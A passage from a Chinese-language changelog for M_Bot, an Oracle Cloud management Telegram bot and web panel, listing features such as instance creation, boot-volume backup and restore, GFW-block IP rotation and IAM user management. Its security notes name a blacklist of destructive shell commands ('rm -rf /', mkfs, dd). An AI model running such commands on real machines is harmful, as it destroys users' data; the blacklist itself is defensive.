- apt 锁等待 + 重试：新装系统首次启动 unattended-upgrades 占着 apt 锁，直接 apt-get 会失败退出；等锁释放（最多 10 分钟），update / install 各重试 3 次
- README 快速开始改成一键安装（中英双语），旧的手动安装步骤改名“手动安装”保留在后

### 修复
- 安装脚本在 nohup / 非交互运行时 stdin 是 EOF，read 返回非零导致 set -e 直接杀掉脚本：每个 read 后加 || true，空输入按“未提供”处理（首尔测试机实测）
- 密码哈希生成时 python -c import 不到 web.auth（安装脚本当前目录不一定是安装目录）：加 PYTHONPATH 指到安装目录，出错时打出 stderr（首尔测试机实测）

### 验证
- 首尔 A1 测试机完整验证：全新安装（自签证书）→ 外网登录页 200 → 自动生成密码登录成功 → 更新重跑 → 卸载重装 → 域名证书失败回落自签 → 重启后服务自启、面板仍可访问；机器人用假 Token 时如实报 InvalidToken

## [1.19.0] - 2026-11-24

### 新增
- 菜单 25 近 3 个月花费改默认一次查全部账号（用户要求 2026-11-24）：逐账号列费用，最后附合计；单账号查失败显示“查询失败”，不影响其他账号
- 云账户（菜单 8）加“增加管理员账号”（用户要求 2026-11-24）：用户名 → 邮箱两步输入，二次确认后创建 IAM 用户并加进 Administrators 组；oci/iam.py 新增 create_user / get_group_id_by_name / add_user_to_group
- 登录页加 Microsoft Clarity 统计（用户要求 2026-11-24）：项目 ID 走 MBOT_CLARITY_ID 环境变量，未配置时不加载，公开仓库不硬编码 ID；目前只加登录页

### 修复
- 用量 API 的 0 元项币种有时是单个空格（" " 是真值），会覆盖掉真正的 SGD 导致费用行不显示币种：新增 _usage_currency 统一 strip 后取币种，三个费用格式化函数共用（2026-11-24 真实数据实测，圣何塞账号）

## [1.18.0] - 2026-11-24

### 新增
- 实例详情加引导卷备份（用户要求 2026-11-24）：备份与恢复放一排，备份在前（机器人端与网页版同步）；点备份直接给该实例当前启动盘做 FULL 备份
- 备份满 5 个先删再建（用户要求 2026-11-24）：免费账号备份满 5 个时，实例详情点备份不再自动删最早备份，改提示“备份已满 5/5 个，请先删除旧备份再创建”，并给删除历史备份入口；网页版同样返回 409 并弹出删除弹窗（菜单 7 / 启动盘页的自动删最早逻辑不变）
- 实例详情加删除历史备份（用户要求 2026-11-24）：列出本实例当前启动盘的备份，多选删除（机器人端勾选键盘 + 二次确认，网页版复选框 + 批量删除接口）
- 切换账号/区域不弹新框（用户要求 2026-11-24）：账号列表、区域二级菜单都在原来那条消息里改，切换完成回主菜单也一样；编辑失败时退回新发一条
- Oracle 菜单每页 22 项（用户要求 2026-11-24：每页加两行）：第一页显示到 23 号，42 项共 2 页

## [1.17.2] - 2026-11-24

### 修复
- 品牌字眼扫荡（用户反馈 2026-11-24：仓库里不要出现 R-Bot 克隆字眼）：全仓库清掉“R-Bot / 克隆”相关措辞——注释与文档字符串里的“R-Bot 风格/形状”改成面板形状、M_Bot 风格，README 免责声明重写（不再点名原工具），deploy.sh 标题与 systemd 服务描述改成 M_Bot；内部标识同步改名：环境变量前缀 RBOT_ → MBOT_（部署机的 env 文件同步改，旧名不再读取）、JS 命名空间 window.RBot → window.MBot、会话 cookie rbot_session → mbot_session、MCP 服务器名与 SMTP 默认描述改成 mbot、临时文件与 localStorage 键名前缀改成 mbot。部署侧的服务名与路径（rbot-clone-web/bot、/opt/rbot-clone、/root/.rbot-clone.env）仍是旧名，改它们等于迁移部署，另行安排

## [1.17.1] - 2026-11-24

### 修复
- 一键开机在圣何塞/芝加哥账号上报错 CannotParseRequest（用户反馈 2026-11-24：一键开机出错了）：根因是这两个账号没有区域开机配置，`get_deploy_defaults` 静默回落到新加坡部署值（新加坡可用域/子网/镜像），而 CLI 指向该账号自己的区，跨区请求被 OCI 判 CannotParseRequest；现开机表单校验新增区域一致性检查（可用域所属区域与工作区域不一致时直接报错，提示先配好该区域或切到已配置的账号/区域），一键开机、保存预设、加载预设、确认后启动四处都拦；网页版创建接口同步加区域校验。另：圣何塞（ACCOUNT2）与芝加哥（ACCOUNT3）的区域开机配置已补齐（可用域/子网/Ubuntu 24.04 与 OL 9.8 双架构镜像，配置只放部署机不进仓库），探针验证通过：圣何塞真开出一台 E2（随即删除），芝加哥返回 LimitExceeded，请求解析均正常
- 网页创建默认硬盘 47GB 一直失败：显式指定启动盘大小时 OCI 最少要求 50GB，47 只能是镜像默认值；创建表单硬盘留 47 或空时改发 null（用镜像默认 47GB），48/49 明确报错，显式指定只接受 50–200；表单下方加说明文字

## [1.17.0] - 2026-11-24

### 功能
- 引导卷恢复到实例（用户要求 2026-11-24：增加一个引导卷恢复到实例；语义经用户确认：替换这台的启动盘，停机换盘，原地恢复）：实例详情页新增“💾 引导卷恢复”按钮（只对运行中 / 已停止的实例显示），点开列出该实例当前启动盘的 AVAILABLE 备份，选备份并确认后后台执行：从备份创建新启动盘（与实例同一可用域）→ 调 OCI 原生换盘接口替换启动盘（`update-instance-source-via-boot-volume-details`，OCI 自己停机→换盘→恢复原状态；在运行的回到运行中，原来已停止的保持停止）；换盘失败时实查挂载关系与实例状态确认回滚结论：旧盘仍挂着且状态已恢复说明 OCI 已自动回滚，删掉未挂上的新盘；新盘已挂上则绝不删盘并报手动检查；旧盘只拆不删，仍占启动盘额度，确认新盘没问题后请在启动盘页面手动删除；新盘创建前做启动盘额度预检（200GB 免费额度），不够时直接拒绝不动实例；同一实例同时只允许一个换盘任务。进度与结果走 TG + Bark 双通道通知。实现说明：手动拆盘+挂盘行不通，从备份恢复的启动盘调 attach 会被 OCI 拒绝（Conflict，只能挂回原实例），必须走原生换盘接口；首尔实机验证通过
- 网页版同步：实例详情弹窗新增“引导卷恢复”按钮（只对运行中 / 已停止的实例显示），点开弹窗选备份并确认，起后台任务跑换盘，跳任务页看进度；新增 GET /api/instances/{id}/boot-backups（该实例启动盘的可用备份列表）与 POST /api/instances/{id}/restore-boot-volume（body {backup_id, confirm}，confirm 必须为 true；同一实例已有换盘任务在跑时返回 409）

## [1.16.0] - 2026-11-24

### 功能
- 本月流量（菜单 19）自动安装依赖（用户要求 2026-11-24：每个 VPS 里如果没有安装 vnstat / python3 都需要默认安装）：查流量时某台主机没装 vnstat（stderr 含 "vnstat ... not found" 才认，其他失败不触发），机器人自动 SSH 上去跑 `apt-get update && apt-get install -y vnstat python3 curl && systemctl enable --now vnstat`（非交互，三件套齐了直接返回不碰 apt），装好重试一次查询；刚装好的主机在流量行下标注"vnstat 刚自动安装，数据从现在开始统计"（新装的 vnstat 没有历史数据）；安装失败时显示"vnstat 未安装，自动安装失败"（apt 被占用或无网络时稍后重试），不影响其他台。只支持 Debian/Ubuntu（apt-get 系）；安装超时 300 秒

## [1.15.0] - 2026-11-24

### 修复
- 账号名扫荡（用户反馈 2026-11-24：一键测活消息里显示 DEFAULT / ACCOUNT2 / ACCOUNT3，要求检查其他选项是否也需要替换）：全仓排查用户可见的账号名，凡是直接显示 OCI 配置键名的地方一律改成主区中文名——机器人端：菜单 15 一键测活（多区账号后缀区数）、/me 命令（账号列表与各账号 RUNNING 数）、菜单 2 实例列表标题（用顶行同一套显示名，非主区工作区域后缀区域名）、菜单 3 被暂停开机列表标题、每日报告的配额标题、A1 配置体检标题、删 API 用户时的“当前账号”提示；网页端：配额页顶部账号名、总览页云报告各账号名（后端新增 profileLabel 字段，前端优先用它，旧缓存没有时回落配置键名）。以下仍显示配置键名是正确的，未改：上传 OCI 配置（/uploadapi 与 /oci 流程）里用户正在添加的 profile 键名本身

## [1.14.0] - 2026-11-24

### 功能
- 网页版多区订阅二级菜单（用户反馈 2026-11-24：网页版没有多区订阅的二级菜单，机器人端 v1.7.3 早有了）：实例 / 启动盘 / 配额 / 创建实例 / GFW 换 IP 五个带账号下拉的页面，账号旁新增区域下拉——多区订阅的账号才显示（单区账号隐藏，与机器人端一致）；切换区域后该页数据按新区域重新加载，切换账号时区域重置为新账号的主区；选择存 localStorage，各页共享
- 后端区域透传：GET /api/profiles 每个账号新增 regions 列表（订阅的全部区域，主区排第一，含中文名与 isHome 标记；订阅列表查不到时只含主区）；resolve_profile / get_oci_client 新增 region 参数（不传用主区，传了校验必须在该账号订阅区域里，否则 400；订阅列表查不到时放行，与机器人端一致）；带 ?profile= 的接口统一新增 ?region=（实例 15 个、启动盘 6 个、备份 7 个、配额 4 个、邮件 4 个、对象存储 6 个、GFW 实例列表各接口）；创建接口 body 新增 region 字段，创建表单默认值接口也接受 ?region=（按 (profile, region) 取区域配置，首尔账号切到首尔时自动填首尔的子网）；实例列表服务端缓存键加区域维度，前端缓存键同步加区域

## [1.13.0] - 2026-11-24

### 功能
- 创建表单网络字段自动填充（用户反馈 2026-11-24：可用域/子网不知道怎么填，应该自动选择）：新增 GET /api/create/defaults 接口，按所选账号的区域从部署配置里取可用域与子网（与机器人开机表单同一套 get_deploy_defaults：环境变量 MBOT_PLAN_* 是主区默认值，region_plans.json 里有该区域配置时用该区域的），打开创建页与切换账号时自动填入，仍可手动修改；未配置时返回空串留空手填；所选账号的区域与部署默认值所属区域不符时可用域/子网也留空，不把主区的子网填到别的账号导致创建失败
- SSH 公钥文件改为可选项（用户反馈 2026-11-24：有上传的密钥就填，没有就不填）：服务器上已有公钥文件时自动填入路径，没有时留空；POST /api/create 不再要求 ssh_keys_file，留空时 Grabber 不传 --ssh-authorized-keys-file，只靠 root 密码登录（root 登录默认开启）

## [1.12.0] - 2026-11-24

### 功能
- Bark 加密 Key 自动生成（用户要求 2026-11-24）：菜单 43 与面板“Bark 通知”页新增“🎲 自动生成 Key”按钮，一键生成 32 位随机 Key（16 字节随机数 hex 编码，等价于 `openssl rand -hex 16`；注意 `openssl rand -hex 32` 得到 64 位，太长了不能直接当 Key）。生成前先出确认页（旧 Key 生成后立即失效）；生成后 Key 只显示一次，并附二维码，Bark App 扫码就能添加（也可以手动复制）。机器人端发二维码图片，网页端弹窗里显示二维码；segno 未安装时没有二维码，只显示文字 Key

## [1.11.0] - 2026-11-24

### 功能
- 开机默认 root 密码改 UUID（用户要求 2026-11-24）：抢机默认生成 UUID4 的 32 位十六进制当 root 密码；确认页就显示密码（机器人不会记忆，提醒保存），点“开始抢机”后复用同一份；网页版创建页同步：root 登录开关默认开启，密码框默认预填随机 UUID，可重新生成，提交后弹窗只显示一次
- 开机成功通知照 R 探长格式重排（用户截图反馈 2026-11-24）：标题“🎉 恭喜，开机成功！”，字段按账号 / cpu 类型 / cpu 数量 / 内存大小 / 硬盘选择 / root 密码 / 公钥 / 开机数量（第 i/N 个）/ 花费时间 / 抢机次数 / 开机地区（区域代码 + 中文名）/ ip 的顺序，末尾带“注意📢：root 密码机器人不会记忆”提醒；网页版开机也做双通道通知（TG + Bark，Bark 未设就只推 TG），付费形状额外发置顶提醒
- Bark 补齐（用户反馈 2026-11-24：机器人和网页里都找不到 Bark 设置）：机器人新增顶层命令 /bark 直达设置页（菜单 43 还在）；面板新增“Bark 通知”页（地址 + 32 位 Key + 测试推送 + 开关），与机器人共用 tgbot/data/bark.json；命令菜单 20 → 21 个
- 账号列表显示实际订阅区数（用户反馈 2026-11-24）：切换账号列表用顿号格式（如“新加坡、3 个区”），区数实查订阅区域算出来；只有一个主区的账号不加后缀

### 修复
- Grabber 防重复建误把已终止实例当成功（真 Bug，2026-11-24 首尔实测定位）：15 分钟窗口内同名 TERMINATED 实例也被当作“上次创建成功”返回，现只认 RUNNING / PROVISIONING / STARTING 状态的实例
- 切换账号/区域后直接回主菜单（用户反馈 2026-11-24）：切换成功时编辑当前消息变回 /oracle 主菜单（带确认行），同时删除中间的账号/区域列表消息，不再留多条残留；双击回调 5 秒内去重，不再重复发两条确认
- 已删除的启动盘彻底不显示（用户要求 2026-11-24，推翻 v1.8.1 的分组/折叠方案）：机器人菜单 7 与网页 Volumes 页都过滤掉 TERMINATED / TERMINATING 的盘，已删除分区删除
- 品牌残留扫荡（用户截图反馈 2026-11-24）：登录页大标题与 Logo 字母 R 改成 M_Bot / M，顶栏 Logo 字母 R 改 M，/start 欢迎语“我是 M_Bot 机器人”改成 M-探长；代码注释与 JS 内部命名空间里的旧品牌字样是内部实现，不影响用户看到的内容
- README 免责声明按用户给定文案更新（中英双语）；新增 CHANGELOG.en.md 英文版更新日志，今后每版双语同步

## [1.10.0] - 2026-11-24

### 功能
- GFW 自动换 IP（菜单 16，用户要求 2026-11-24）：菜单 16 从占位改成“GFW自动换IP”。每 30 分钟从中国大陆探针（RIPE Atlas，电信/联通/移动混合）ping 已开启的实例公网 IP，多数探针不通即判定被墙，自动换 IP 再检测，直到换到可用的为止；每次换 IP 都发双通道通知（TG + Bark，没设 Bark 就只发 TG——Bark 是可选项）；单轮最多换 5 次，换满仍被墙就暂停等下个周期；上报探针少于 3 个时结论为未知，不换 IP
- 检测走 RIPE Atlas 正规 REST API（新模块 tgbot/gfw.py）：itdog 自 2026-10 起任务端点强制点选验证码、17CE/BOCE 要付费积分，Atlas 免费账号可领 5 万积分，一次检测约几十积分；API Key 在菜单 16 里设置（只存本机 0600，不回显），设置步骤见 README；网页版同步：面板新增“GFW 换 IP”页（Key 设置 + 逐台开关 + 上次检查 + 立即检查），与机器人共用 tgbot/data/gfw.json

## [1.9.0] - 2026-11-24

### 功能
- 备份多选删除（用户要求 2026-11-24）：机器人备份列表新增“多选删除”模式（逐个勾选 ☑️/☐，再点“删除所选”二次确认，单个失败不影响其他）；网页版 Volumes 页备份表加复选框列 + 全选 + “删除所选”按钮（新接口 POST /api/boot-backups/delete-batch，逐个删除并返回成功/失败清单）
- 付费账号开关（用户要求 2026-11-24）：每账号一个“付费”标记（默认免费），机器人备份列表与网页配额区都能切换，两端共用 tgbot/data/paid_profiles.json；付费账号备份不限 5 个（配额接口返回 paid=true、limit=null、full=false）
- 免费账号备份满了自动删最旧的再建（用户要求 2026-11-24：不用等确认）：机器人与网页创建备份时都不再弹窗确认，服务端直接删最早备份再创建（带 LimitExceeded 重试），结果消息里说明删了哪个；原 deloldestbb 确认分支保留（旧消息按钮误点仍能用）
- 非免费规格实例置顶提醒 + Bark（用户要求 2026-11-24，一定做）：开机成功后若形状不在免费层（A1.Flex / E2.1.Micro 之外），额外发一条置顶提醒（Telegram 消息置顶，1:1 私聊实测可用）+ Bark 推送；每日账单检查发现付费实例（停了 / 停失败 / 在保护名单里跑着）时同样置顶告警，纯费用变化不置顶
- 删掉 /oracle 菜单里的 13. profile管理（用户要求 2026-11-24：菜单顶行已有“切换账号”按钮，菜单里的 13 号是重复入口，没必要留）；其余编号保持不动（不重新编号），切换账号功能本身不变（o:profiles 回调 + 顶行按钮 + 二级区域菜单都还在），菜单总数 43 → 42

## [1.8.1] - 2026-11-24

### 修复
- 磁盘列表清理（用户反馈 2026-11-24：截图里 11 块已删除的旧测试盘把 3 块在用的盘淹没了，文字和按钮还重复两份）：机器人菜单 7 按状态分组（🟢 可用在前、⚫ 已删除在后单独分组，组头按钮点它只应答），文字只留标题 + 各组数量（容量标在可用组后面，不再跟总数混在一起），按钮是唯一的列表（与 v1.7.0 实例列表改版同模式）；孤儿盘标记移到按钮上（🗑️）
- 已删除的启动盘详情页不再给扩容 / 备份 / 删除按钮（墓碑记录上这些操作都无效）；扩容 / 备份 / 删除回调加状态守卫，旧消息按钮误点时提示“该启动盘已删除，无法操作”
- 网页版 Volumes 页同步：主表只放未删除的盘（AVAILABLE 在前），已删除的盘收进默认折叠的分区（点开才看），已删除行的操作列显示“已删除”不给按钮；加载中 / 加载失败时分区自动隐藏，防切账号旧数据闪烁

## [1.8.0] - 2026-11-24

### 功能
- Bark 通知（新模块 tgbot/bark.py + 菜单 43“Bark 通知设置”）：AES-256-CBC 加密推送（与 send_bark.py 同规格，cryptography 加密、openssl 命令行兜底，两者逐字节一致）；菜单里设 Bark 地址、32 位加密 Key、测试推送（不依赖开关）、开关；配置存 tgbot/data/bark.json（0600 权限），地址脱敏显示、Key 绝不回显；环境变量 MBOT_BARK_URL / MBOT_BARK_KEY 可作默认值
- 开机成功双通道推送（TG + Bark）：抢机成功后自动推送，格式照 R 探长成功消息（账号、地区、CPU 类型/数量、内存、硬盘、抢机次数、花费时间、公网 IP；设了 root 密码才带密码行）；Telegram 直接 HTTP 调 Bot API（daemon 线程里也能发）；公网 IP 查不到时重试 3 次，仍查不到写“获取中”；通知失败只记日志，不影响抢机任务
- 菜单 19 流量改 vnstat（用户要求 2026-11-24）：不再查 OCI 用量接口（出站恒 0.00 GB 是错的），改用用户自己的 vnstat 口径——每台 IP + 中文城市名（ip-api.com）+ 当月入站/出站 GiB，末尾合计；连不上的实例单独标原因；菜单改名“19. 本月流量”
- 账单预警每日任务（搬 check_billing.py 的逻辑，改走 OCI CLI）：每天北京时间早上 8 点检查三账号本月费用 vs SGD 1 预算；付费 RUNNING 实例自动 STOP（只停机不删除，工作服务器保护名单绝不停）；免费额度超限（A1 > 4 核/24GB、E2 > 2 台）告警；有变化才双通道通知（费用新增 > 0.01、停了付费实例、超限、检查失败），无变化静默；已超预算但无新增时不重复打扰（已知历史账单不每天告警）

## [1.7.3] - 2026-11-24

### 功能
- 菜单 1 表单顶部加一键开机（默认 AMD）：E2.1.Micro + Ubuntu + 1 台 + 镜像默认盘（47GB）+ 公钥 + root 登录开 + 公网 IP，点后进确认页（原菜单 1 预设一键的模式，不覆盖用户正在填的表单；表单过期时也能用）
- 实例命名改短（用户反馈 2026-11-24）：AMD 免费实例 `AMD_YYYY-MM-DD`、ARM 实例 `ARM_YYYY-MM-DD`（北京时间日期）；其他形状沿用旧格式；面板创建页留空自动生成的名字同规则
- 创建表单 root 登录默认开启（用户要求建完实例一定能 root 登录）；一键 AMD 也默认开 root
- 区域二级菜单（用户反馈 2026-11-24）：菜单 13 点多区账号先出二级区域菜单（实际读取订阅区域，Home 标“（Home）”，当前区域标 ✅），点区域切换工作区域；/oracle 菜单顶行与切换菜单显示当前区域（如“新加坡 · 首尔”）；切账号时区域重置为新账号主区
- 区域开机配置（region_plans.json，按 profile + 区域双键查）：切换工作区域后开机用该区域的可用域 / 子网 / 镜像；未配的区域回退到主区环境变量默认值；子网按租户隔离，不同账号同区域不串用

### 修复
- Grabber 防重复建只认 15 分钟内创建的同名实例为“上次创建成功但响应丢失”（日期名同日再开机不再误把旧实例当新开的）；查不到创建时间时按旧行为处理
- 开机启动前实例名去重：同日同类型再开机时自动加 -2、-3 后缀（批量开机整组检查），去重失败不阻塞开机
- 实例名日期用北京时间（UTC 时间转北京时间后再取日期，避免凌晨时段日期差一天）

## [1.7.2] - 2026-11-24

### 功能
- 流量守护（菜单 37）按用户自己的 auto_limit.sh 重做（用户截图反馈 2026-11-24）
  - 动作三选一（按钮循环切换）：仅通知 / 阻断断网（iptables 熔断，切断外网出站，SSH 逃生门保留）/ 限速200K（tc htb 限流到 1600kbit ≈ 200KB/s）；原“自动关机”动作取消（旧配置里的 shutdown 读出来回退到仅通知）
  - 阈值改低：预设 10GB / 20GB / 200GB / 9TB（9216GB 封顶），默认 200GB（照脚本的 LIMIT_GB）；整 TB 的阈值显示为 TB（如 9TB）
  - 本月流量改用 vnstat 自然月统计（SSH 到实例上查并汇总，替代一直显示 0.00GB 的 OCI 用量接口）；菜单里注明几台可达、几台连不上
  - 新增“🔓 解除限制”按钮：在运行中实例上删阻断链与限速规则（也能清掉主机上 auto_limit.sh 触发的限制）
  - 触发时按动作在全部运行中实例上执行，逐台汇报结果；未配置 SSH 密钥时只能仅通知（菜单与触发时都明确提示）
  - 守护用专用 SSH 密钥（环境变量 MBOT_GUARD_SSH_KEY，部署时生成并把公钥加到各实例）

## [1.7.1] - 2026-11-24

### 功能
- 菜单 20 免费额度改三级导航：先出账号列表（每个账号点开看详情），订阅了多个区域的账号出二级区域菜单（Home 区域标“（Home）”），点区域看该账号在该区域的额度（标题如 `[新加坡 · 首尔]`，OCI 客户端按区域查询）；单区账号点开直接显示，不出二级菜单（用户截图反馈 2026-11-24）
- /oracle 菜单顶行加切换账号按钮（`🔄 切换账号：新加坡（3 个区）`，点开菜单 13），不用再翻到菜单 13 才能切换；菜单显示名只读缓存不调 OCI，机器人启动时后台预热订阅区域缓存（用户截图反馈 2026-11-24）
- 面板账号下拉与机器人切换菜单统一：显示主区中文名，多区账号后缀区数（如 `新加坡（3 个区）`）；`/api/profiles` 新增 `regionCount` 与 `displayName`（订阅区数查 `iam region-subscription list`，缓存 1 小时）
- 菜单 18 订阅信息：有几个账号显示几个（原来只显示当前账号），每个账号一段（主区中文名 + 租户名 + Home 区域 + 描述），单个账号查失败时单列“查询失败”不影响其他账号（用户截图反馈 2026-11-24）
- 区域中文名新增首尔（ap-seoul-1），机器人与面板同步

### 修复
- 菜单 8 云账户用户列表：文字只剩标题 + 数量，按钮是唯一的列表（`👤 用户名`，非 ACTIVE 后缀中文状态词），邮箱在详情页看；原来文字列表和按钮列表同时出现、邮箱换行看着乱（用户截图反馈 2026-11-24，与实例列表同款改法）
- 菜单 13 账号切换：按主区中文名显示账号（新加坡 / 圣何塞 / 芝加哥），订阅了多个区域的账号后缀区数（如 `新加坡（3 个区）`）；区数查 `iam region-subscription list`，缓存 1 小时，查失败时只显示主区名；切换确认消息也用显示名
- 操作流程消息清理（用户截图反馈 2026-11-24：改完名只留结果这一条信息）：文字输入提示在用户回复后删除（发新提示前先删旧提示，重复点按钮不再攒多条）；二次确认框在操作完成后删除，只留结果消息；覆盖改名、重装、用户改描述/邮箱、删除用户、从备份恢复、SSL 加域名、Email 发件人八个流程

## [1.7.0] - 2026-11-24

### 功能
- 启动卷备份与恢复（M_Bot 独有）：面板启动盘页 + 机器人菜单 7，双边都有
  - 创建 FULL 全量备份，默认名 `<卷名>-backup-YYYYMMDD-HHMM`（北京时间）
  - 免费额度检查（上限 5 个/区域）：满了提示最早备份信息，可一键删除最早备份并继续
  - 从备份恢复出一台新实例（原机不动）：两步走（先从备份建启动卷，再用新盘开机），形状默认用来源实例的（查不到用 A1 1核/6GB），恢复前做 A1/E2 与启动盘额度预检
  - 备份列表只显示未删除的备份（TERMINATED / TERMINATING 不显示，与配额计数一致）
- 创建实例默认启动盘 50GB → 47GB（与 OCI 镜像默认一致；API 默认值、创建页输入框、三个预设卡片同步改）
- 机器人实例列表按状态分组显示（运行中→已停止→已终止→其他，空组不显示；已终止的不隐藏，单独分组）；按钮就是唯一的列表，每台按钮显示 `名称 · A1/E2 · 公网 IP`（无 IP 时显示状态词），文字只剩标题 + 各组数量，不再逐台重复（用户反馈：原来文字列表和按钮列表同时出现两份）

### 修复
- 删最早备份后立即创建撞上 OCI 配额同步延迟报 LimitExceeded：创建失败时自动重试（最多 5 次，间隔 15 秒；实测 2026-11-24 芝加哥）
- Volumes 页切换账号：先清空列表并显示“加载中…”（含配额标题，不再闪旧账号的数字），加载加代次 guard，快速切换时旧代次的异步结果不再写回，避免新旧数据串台（浏览器实测 2026-11-24 挖出：第一版只清空了列表，配额标题仍闪旧数字）
- 备份名时间戳从 UTC 改成北京时间，与面板显示的创建时间一致（浏览器实测 2026-11-24）

## [1.6.0] - 2026-11-24

### 功能
- 实例页改卡片布局：卡片显示名称+状态徽标、公网 IP、Shape、规格、启动盘（大小·VPU+状态徽标+已附加徽标）、创建时间；按钮矩阵：SSH、关机/启动/重启、串行控制台、重命名、升降级（仅 A1）、修复、重置镜像、IP 管理、启动盘、删除、删除（保留启动盘）
- IP 管理弹窗：换 IP / 附加 IPv6 / 删除 IPv6 集合在一个弹窗里
- 启动盘弹窗：显示大小 / VPU / 状态 / 挂载状态 / OCID，可在线扩容（只能扩不能缩）
- 删除（保留启动盘）：终止实例但保留引导卷，之后可在启动盘页删除；确认框写明占用 200GB 免费额度

### 修复
- 切换 Profile 时先清空列表再加载，修掉 v1.3.0 切换时一帧旧数据闪过的问题

## [1.5.0] - 2026-11-24

### 功能
- Telegram 命令菜单：机器人启动时注册 20 个命令到 Telegram 菜单（/start /help /oracle /instances /domain /azure /aws /gcp /do /vf /solusvm /oci /command /pubkey /uploadapi /oproxy /clearlock /raninfo /me /admin），对照 机器人小助理的菜单文案
- /me：查看我的信息（TG ID、用户名、面板版本、各账号 RUNNING 实例数）
- /admin：管理员菜单（面板状态、重启面板/机器人服务、查看版本，重启需二次确认）
- /oci：上传 Oracle 或 Azure 配置文件（校验后追加 profile；私钥不经 Telegram，需自行 scp）
- /clearlock：清除面板登录失败锁定（重启面板服务，锁定状态在面板进程内存里）
- /raninfo：重置面板管理员随机密码（pbkdf2-SHA256 哈希写 env、明文写密码文件 600、重启面板，新密码只私发一次）
- 六个云命令（/azure /aws /gcp /do /vf /solusvm）：未配置时回复配置方法，已配置但模块是 stub 时直说功能尚未实现，绝不编造数据

## [1.4.0] - 2026-11-24

### 功能
- 实例操作补全：详情弹窗（公网/私网 IP、IPv6 地址、启动盘大小）、换 IP、附加/删除 IPv6、升/降配 A1、一键修复
- 换 IP：先删旧临时 IP 再绑新保留 IP（OCI 拒绝给已绑公网 IP 的内网 IP 再绑新 IP），须 confirm=true
- 升/降配：仅 A1.Flex，1–4 核 / 1–24GB 免费额度校验，直接改规格由 OCI 自动重启（显式关机曾卡 17 分钟）
- 一键修复：查实例状态/主 VNIC/公网 IP，缺公网 IP 时自动补一个临时 IP 并报告三项检查结果
- IPv6 三函数从 Telegram 处理器移入 oci/network.py，面板与机器人共用同一实现

### 修复
- 换 IP 时判断"有无公网 IP"改用 VNIC 的 public-ip 字段：AD 作用域的公网 IP 列表查不到 REGION 作用域保留 IP，会误判为无 IP

## [1.3.0] - 2026-11-24

### 性能
- 实例页：各实例公网 IP 并行获取 + 服务端 30 秒缓存 + 前端 15 分钟缓存；冷启动约 5 秒（原来 10–20 秒），缓存命中毫秒级
- 云报告：三个账号并行汇总 + 两层缓存；冷启动约 7 秒（原来 30–60 秒以上），总览页加刷新按钮

### 功能
- 新增 GET /api/profiles：返回账号列表（名字 + 区域 + 中文区域名）
- 实例 / 启动盘 / 配额 / 创建四页加动态账号下拉（"名字 · 区域中文名"），切换后带 ?profile= 重载，localStorage 记忆上次选择；无独立区域选择器（区域是账号自带属性）
- 创建页加自定义镜像 OCID 输入框：非新加坡账号创建时可填该区域镜像

### 修复
- 实例页的终止 / 改名 / 重装 / 控制台 / 批量操作之前都不带 ?profile=，在非默认账号下会误操作默认账号，现全部带上当前账号（启动盘页同理）

## [1.2.2] - 2026-11-24

### 修复
- 创建实例页 A1 规格上限改成免费额度：单台最大 4 OCPU / 24GB（原来显示硬件上限 80 核 / 512GB，容易误开付费规格）；前后端双重校验，超过返回 400
- Telegram 菜单 1 表单同步：核心选项 1/2/4、内存选项 1/6/12/24，自定义值同样按 4 核 / 24GB 校验
- 创建页镜像提示改成人话（不再提 web/config.py 内部文件名）

## [1.2.1] - 2026-11-24

### 改动
- Web 面板品牌统一改成 M_Bot：全部页面标题、顶栏 Logo、登录页、Telegram 验证码短信签名统一改为 M_Bot Oracle开源管理面板

## [1.2.0] - 2026-11-24

### 功能
- 菜单 1（开机）改成 M_Bot 风格按钮矩阵创建表单：CPU 类型 / 系统 / 核心 / 内存 / 硬盘 / 数量 / 延迟每行点选（再点取消），延迟选两个值为区间随机
- 批量创建：一次最多 4 台，配额预检按数量×规格计算；root 登录随机密码（只在启动消息里显示一次）；公网 IP / IPv6 开关；开机脚本支持上传文件或粘贴文本
- 表单可保存为快捷开机（菜单 17 一键开机）；CentOS 映射为 Oracle Linux（需配 MBOT_IMAGE_OL_* 镜像）
- 修复旧 Bug：旧预设流程没把 OCPU/内存传给 Grabber，A1 预设实际都按默认规格创建

## [1.0.1] - 2026-11-24

### 改动
- 项目改名：M-探长 → **M_Bot Oracle开源管理面板**（仓库 jimu2000/m-tanzhang → jimu2000/M_Bot，旧地址自动跳转；Telegram 机器人仍叫 M-探长）

## [1.0.0] - 2026-11-24

首个完整版本。Telegram 机器人 /oracle 菜单 42 项，Web 面板 + Web SSH，1318 个单元测试全过，已部署验证。

### 功能
- OCI 实例全生命周期：创建（抢机）、列表、详情、启停、重启、终止、升降配、改名、重装、串行控制台
- IP 管理：保留 IP 创建/删除、实例换 IP、IPv6 创建/删除/列表
- 磁盘管理：启动盘列表/扩容、VPU 修改、孤儿盘清理
- 云账户管理：用户详情、改描述、改邮箱、API 密钥列表/删除、删除用户（自用账号保护）
- 批量操作：批量启停/重启/删除、A1 配置体检
- 监控：实例监控通知、监控自启、流量守护（仅通知/自动关机）、停机保活、域名 SSL 到期提醒、每日报告
- 客户端工具：远程 Shell（/command）、公钥管理（/pubkey）、代理管理（/oproxy）、上传 API 配置（/uploadapi）
- 抢机计划、对象存储、Email Delivery、证书管理、巡检计划、云报告
- Cloudflare DNS 管理（Web 面板 + /domain）
- Web 面板：登录锁定、会话管理、图形验证码（可选）、Telegram 验证码登录、SFTP 文件面板（分块上传带进度）、批量命令、终端收藏夹
- MCP 服务器（6 个工具，JSON-RPC over stdio）
- 内存占用/清除（防闲置回收）、一键测活、快捷开机预设

### 安全
- 配置全部走环境变量，源码无真实凭据
- 写操作二次确认；终止实例默认永久删除引导卷
- 危险命令黑名单（rm -rf /、mkfs、dd 等）
- 登录失败锁定（5 次起，时长翻倍，30 分钟封顶）

## 2.14.1 (2026-11-27)

- 修复 IAM 用户管理在窄屏下表格挤压、操作按钮纵向堆叠的问题：用户列表改为响应式卡片布局，手机端操作按钮三列自适应。
- Bot API 专用用户策略新增 `manage users in tenancy`，支持面板/机器人管理 IAM 用户和重置控制台密码；该权限可管理租户内所有 IAM 用户及其凭据，创建前明确提示高权限范围。
- 修复控制台密码重置失败时把 OCI 原始 ServiceError JSON、请求 ID 和 endpoint 直接显示给用户的问题；Web 面板与 Telegram 共用的重置函数现在返回可操作的中文诊断提示。
- 完善 `NotAuthorizedOrNotFound` 的排查指引：检查 API 用户 tenancy 级管理用户凭据权限、目标用户状态及 Identity Domains 类型。OCI 权限拒绝仍由 Oracle 服务端执行，应用不会尝试绕过。
